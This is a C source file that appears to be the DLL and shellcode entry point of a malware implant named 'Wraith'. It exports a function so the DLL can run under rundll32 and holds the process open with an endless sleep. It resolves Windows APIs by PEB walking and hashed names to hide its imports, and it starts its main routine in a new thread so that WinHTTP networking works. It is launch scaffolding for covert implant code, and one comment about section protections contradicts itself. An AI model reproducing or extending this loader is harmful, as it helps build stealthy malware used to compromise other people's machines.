#include <Wraith.h>

#ifndef SHELLCODE
/* Export this for rundll32 or any other program that requires and exported functions */
DLLEXPORT VOID Start( )
{
    /* prevent exiting if started using rundll32 or something */
    PVOID Kernel32  = LdrModulePeb( H_MODULE_KERNEL32 );
    VOID ( WINAPI *DoSleep ) (
        DWORD
    ) = LdrFunctionAddr( Kernel32, H_FUNC_SLEEP );

    // calling sleep lowers the CPU consumed in this loop
    while ( TRUE ) {
        DoSleep( 24 * 60 * 60 * 1000 );
    }
}

/* the dll got mapped by a real loader so every section already sits at
 * the right protection, no span flip needed */
static DWORD WINAPI WraithThread( PVOID ModuleInst )
{
    WraithMain( ModuleInst, 0, 0 );
    return 0;
}
#endif

/* this is our entrypoint for the Dll (also for shellcode) */
DLLEXPORT BOOL WINAPI DllMain(
    IN     HINSTANCE hDllBase,
    IN     DWORD     Reason,
    _Inout_ LPVOID    Reserved
) {
    PVOID Kernel32 = NULL;
    HANDLE ( WINAPI *NewThread ) (
            LPSECURITY_ATTRIBUTES,
            SIZE_T,
            LPTHREAD_START_ROUTINE,
            LPVOID,
            DWORD,
            LPDWORD
    ) = NULL;

    if ( Reason == DLL_PROCESS_ATTACH )
    {
#ifdef SHELLCODE
        /* we dont need to make a new thread since we get loaded by our
         * shellcode loader stub. it calls the entry directly */
        /* a proper loader maps the sections with the right protections
         * already, the blob entry only needs the flip */
        WraithMain( hDllBase, 0, 0 );
#else
        /* winhttp does not like http requests from inside DllMain
         * (ERROR_INVALID_STATE) so start our own thread and return.
         * the thread only carries one pointer so wrap it */
        Kernel32  = LdrModulePeb( H_MODULE_KERNEL32 );
        NewThread = LdrFunctionAddr( Kernel32, H_FUNC_CREATETHREAD );

        NewThread( NULL, 0, C_PTR( WraithThread ), hDllBase, 0, NULL );
#endif
        return TRUE;
    }

    return FALSE;
}
